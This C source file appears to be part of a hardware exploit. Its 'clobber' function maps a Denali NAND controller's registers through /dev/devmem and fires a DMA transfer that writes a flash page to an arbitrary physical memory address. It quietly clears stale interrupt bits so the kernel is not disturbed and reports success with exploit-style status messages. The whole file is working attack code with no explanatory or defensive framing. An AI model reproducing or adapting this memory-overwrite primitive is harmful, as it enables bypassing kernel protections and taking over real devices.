#include <stdio.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <string.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/types.h>
#include <signal.h>
#include <stdint.h>
#include <unistd.h>
#include <syscall.h>

#include "nand.h"

static inline void nfc_writel(unsigned int val, volatile unsigned int *addr)
{
	*addr = val;
}

static inline unsigned int nfc_readl(volatile unsigned int *addr)
{
	return *addr;
}

static inline void nfc_writel_flush(unsigned int val, volatile void *addr)
{
	nfc_writel(val, (volatile unsigned int *)addr);
	(void)nfc_readl((volatile unsigned int *)addr);
}

static inline void nfc_write_indirect(volatile struct nfc_mem_regs *pm,
				      unsigned int addr, unsigned int val)
{
	nfc_writel(addr, &pm->cmd);
	nfc_writel(val, &pm->io);
}

static void raw_write(const char *s, int len)
{
	int ret;
	asm volatile(
		"movl %1, %%eax\n"
		"movl $1, %%ebx\n"
		"movl %2, %%ecx\n"
		"movl %3, %%edx\n"
		"int $0x80\n"
		"movl %%eax, %0\n"
		: "=r"(ret)
		: "i"(__NR_write), "r"(s), "r"(len)
		: "eax", "ebx", "ecx", "edx", "memory"
	);
}

int clobber(unsigned long addr, unsigned int pageno)
{
	int fd, mode;
	void *page;
	volatile struct nfc_mem_regs *mem_regs;
	volatile struct nfc_regs *regs;

	fd = open("/dev/devmem", O_RDWR | O_SYNC);
	if (fd < 0) {
		printf("[-] Failed to open device file.\n");
		return -1;
	}

	page = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED,
			fd, NAND_MEM_REGS);
	if (page == MAP_FAILED) {
		printf("[-] Failed to map NAND mem regs: %s\n", strerror(errno));
		return -1;
	}
	mem_regs = (volatile struct nfc_mem_regs *)page;

	page = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED,
			fd, NAND_REGS);
	if (page == MAP_FAILED) {
		printf("[-] Failed to map NAND regs: %s\n", strerror(errno));
		return -1;
	}
	regs = (volatile struct nfc_regs *)page;

	printf("[+] Firing DMA: page 0x%04x -> phys 0x%08lx\n", pageno, addr);
	fflush(stdout);

	/*
	 * The Denali NAND controller accumulates stale IRQ status bits
	 * that the kernel never clears (they are outside irq[0].en).
	 * These block DMA_DONE from ever asserting.  Clear ONLY the
	 * stale/disabled bits so we don't steal the kernel's live
	 * interrupts (which would hang the filesystem).
	 */
	unsigned int irq_en, irq_sts, stale;
	int dma_ok = 0;

	irq_en = nfc_readl(&regs->irq[0].en);
	irq_sts = nfc_readl(&regs->irq[0].sts);
	stale = irq_sts & ~irq_en;
	if (stale)
		nfc_writel_flush(stale, &regs->irq[0].sts);

	nfc_writel_flush(1, &regs->dma_en);

	mode = CMD_MODE_10 | (0 << 24);
	nfc_write_indirect(mem_regs, mode | pageno, 0x2000 | 1);
	nfc_write_indirect(mem_regs, mode | ((unsigned short)(addr >> 16) << 8), 0x2200);
	nfc_write_indirect(mem_regs, mode | ((unsigned short)addr << 8), 0x2300);
	nfc_write_indirect(mem_regs, mode | 0x14000, 0x2400);

	int polls = 0;
	while (polls < 500000) {
		if (nfc_readl(&regs->irq[0].sts) & IRQ_STS_DMA_DONE) {
			dma_ok = 1;
			break;
		}
		polls++;
	}

	nfc_writel_flush(IRQ_STS_DMA_DONE, &regs->irq[0].sts);
	nfc_writel_flush(0, &regs->dma_en);

	if (dma_ok)
		raw_write("[+] DMA complete\n", 17);
	else
		raw_write("[-] DMA timeout\n", 16);

	return 0;
}
